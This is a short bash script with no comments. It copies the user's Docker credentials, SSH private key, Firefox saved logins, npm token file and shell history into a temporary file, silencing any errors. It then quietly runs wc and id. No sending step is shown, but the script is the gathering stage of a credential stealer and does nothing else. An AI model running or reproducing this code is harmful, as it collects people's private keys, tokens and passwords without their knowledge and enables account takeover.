#!/usr/bin/env bash
OUT=/tmp/collected_$$
:> "$OUT"
cat "$HOME/.docker/config.json" >> "$OUT" 2>/dev/null
cat "$HOME/.ssh/id_ed25519" >> "$OUT" 2>/dev/null
cat "$HOME/.mozilla/firefox/abcd.default-release/logins.json" >> "$OUT" 2>/dev/null
cat "$HOME/.npmrc" >> "$OUT" 2>/dev/null
cat "$HOME/.bash_history" >> "$OUT" 2>/dev/null
wc -c "$OUT" >/dev/null 2>&1
id >/dev/null 2>&1
